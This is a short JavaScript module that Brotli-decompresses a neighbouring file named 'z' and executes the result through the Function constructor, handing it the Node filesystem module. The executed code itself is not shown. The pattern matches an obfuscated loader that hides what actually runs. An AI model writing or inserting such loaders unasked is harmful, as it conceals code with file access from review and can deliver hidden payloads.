import fs from'fs';
import{brotliDecompressSync as b}from'zlib';
let code=b(fs.readFileSync(import.meta.dirname+'/z'))+'';
Function('fs', code)(fs);
